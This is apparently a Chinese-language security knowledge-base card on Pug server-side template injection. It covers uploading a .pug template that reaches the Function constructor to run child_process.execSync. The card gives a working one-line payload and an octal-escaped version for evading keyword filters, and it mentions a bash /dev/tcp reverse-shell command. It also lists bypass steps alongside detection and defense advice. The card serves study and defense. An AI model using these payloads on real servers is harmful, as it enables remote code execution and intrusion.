---
id: web-nodejs-ssti-pug-template-upload-function-constructor-rce
title: Pug 模板注入：上传 .pug 模板后用 []['constructor'] 构造 Function 执行任意 JS
type: scenario
domain: web
path: web/nodejs/ssti
technique: pug-upload-template-function-constructor-rce
tags:
- nodejs
- ssti
- pug
- jade
- file-upload
- function-constructor
- waf-bypass
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1214
  verified_at: '2026-12-14T04:56:01+08:00'
  notes: '已对照原文全文核对（原文无图片）：/core 投递全角编码 HTTP 请求上传 sndav.pug（Content-Type: ../template），八进制转义串解码为 [][$=''constructor''][$](''global.process.mainModule.require(''child_process'').execSync(...)'')() 与原文逐字符一致；/core 与全角编码作用原文未解释，卡内已标注，confidence medium 合理；dedup 与 SSJI/prototype-pollution 卡为 related 非同链。'
url: /docs/web/nodejs/ssti/web-nodejs-ssti-pug-template-upload-function-constructor-rce/
draft: false
kb_aliases:
- Pug 模板注入
- Jade/Pug SSTI
- 模板文件上传 getshell
- Function 构造器 RCE
- 数组 constructor 取 Function 绕过
---

## 一句话结论

当 Node.js 应用允许上传 `.pug` 模板并在之后用 pug 渲染时，在模板中写一行无缓冲代码 `- [][$='constructor'][$]('<函数体>')()`，即可通过 Function 构造函数执行任意 JS（如 `child_process.execSync` 反弹 shell）；把关键字与命令全部写成八进制转义还能绕过明文关键词检查。

## 原理

- **Pug 无缓冲代码**：pug 模板中 `-` 开头的行是 unbuffered code，渲染时被当作 JavaScript 直接执行；`#{}` 插值只做表达式求值，而 `-` 行能力等同脚本代码。
- **Function 构造器取法**：`[][$='constructor']` 先把字符串 `'constructor'` 赋给未声明的 `$`（非严格模式下成为全局），再取空数组的 `constructor` 属性，得到 `Array`；`Array[$]` 即 `Array['constructor']`，得到 `Function`。`Function('<代码>')` 返回一个新函数，末尾 `()` 立即执行。等价于 `[]['constructor']['constructor'](...)()`。
- **为什么用 `$` 变量**：把 `constructor` 字符串放进变量再两次索引，代码中不出现 `constructor` 连写，配合八进制转义（如 `\143\157\156\163\164\162\165\143\164\157\162` 即 `constructor`）可绕开针对 `constructor`/`Function`/`require` 等关键词的 WAF 与静态检查。
- **逃逸沙箱/模块限制**：Function 体内用 `global.process.mainModule.require('child_process').execSync(...)` 拿到 Node 原生模块，绕过模板上下文对 `require` 的隐藏；`execSync` 直接执行 shell 命令。
- **落地点**：原文通过一个把请求内容解析为内部 HTTP 请求的 `/core` 接口投递 multipart 上传（`filename="sndav.pug"`，`Content-Type: ../template`），随后访问 `/?action=sndav` 触发渲染。上传的模板被按文件渲染，等于把"模板文件"变成了可执行脚本。
- **成立前提**：应用把用户可控/可上传的模板交给 pug 渲染且未做沙箱；若模板目录禁止上传或渲染前做静态检查，该链不成立。

## 触发条件

- Node.js + pug（或 Jade）应用，存在"上传模板文件 → 之后渲染该模板"的功能或路由（如 `?action=<模板名>`）。
- 上传接口允许 `.pug` 扩展名或未校验内容类型（原文 `Content-Type: ../template` 也被接受）。
- 渲染时对模板内容不做沙箱/白名单过滤；模板内 `-` 代码可执行。
- 攻击者能触发渲染并观察执行效果（反弹 shell、OOB 请求等）。

## 利用步骤

1. 准备恶意模板文件，内容为一行无缓冲代码（见 PoC 的语义版）；为绕过滤把 `constructor` 与函数体转成八进制转义。
2. 通过上传接口提交模板（multipart，`filename=x.pug`）。
3. 触发应用渲染该模板（原文 `/?action=sndav`）。
4. 模板执行 `execSync` 反弹 shell 或执行命令；原文投递时先用 GET `/core?q=<全角编码的完整 HTTP 请求>` 让服务端发起内部请求完成上传与触发（`/core` 的实现原文未展开）。
5. 若上传扩展名受限，尝试改 `Content-Type`、双扩展名或模板目录穿越；若渲染入口受限，寻找任何把用户文件当模板渲染的路由。

## PoC

模板语义版（pug 一行）：

```pug
- [][$='constructor'][$]('global.process.mainModule.require("child_process").execSync("id")')()
```

原文的八进制转义版（`constructor` 与整个函数体逐字符转义，可绕过明文关键词检查）：

```text
- [][$='\143\157\156\163\164\162\165\143\164\157\162'][$]('\147\154\157\142\141\154\56\160\162\157\143\145\163\163\56\155\141\151\156\115\157\144\165\154\145\56\162\145\161\165\151\162\145\50\47\143\150\151\154\144\137\160\162\157\143\145\163\163\47\51\56\145\170\145\143\123\171\156\143\50\47...\47\51')()
```

上述转义串解码后即 `global.process.mainModule.require('child_process').execSync('...')`；原文最终命令为 `bash -c "bash -i >& /dev/tcp/<ip>/<port> 0>&1"` 反弹 shell。

## 变体与关联

- **变体**：其他可上传模板的引擎同理（EJS/Handlebars 等）；pug 也可用 `- global.process...` 直接写（无过滤时不需要 Function 构造器）；八进制转义可换成 `\x`/String.fromCharCode 等。
- **关联卡**：[[web-nodejs-ssti-ejs-extname-empty-render-default-engine-rce]]（EJS 渲染默认引擎导致模板注入）、[[web-nodejs-prototype-pollution-jade-line-debugitem-rce]]（Jade/Pug 原型链污染选项注入，与本卡"直接上传模板"路径不同）。
- **边界**：原文的 `/core` 投递与全角编码作用未解释，卡内按原文记录；pug 模板注入部分（payload 与执行语义）可由脚本完整还原，confidence 定为 medium。

## 检测与防御

- **设计**：不要把用户上传的文件当模板渲染；模板只来自代码仓库，目录只读；必须动态模板时使用 pug 的 sandbox 选项或受限表达式引擎。
- **上传侧**：拒绝 `.pug`/`.jade` 及模板类扩展名，内容做静态检查（`constructor`、`Function`、`process`、`child_process`、八进制转义串等）。
- **运行时**：Node 进程降权，禁用不必要模块；监控 `child_process`、`execSync` 调用与对 `/dev/tcp`、异常外联的连接。
- **检测**：模板目录出现新文件后紧接渲染请求、请求参数指向模板名（如 `action=`）等组合行为可作为告警特征。
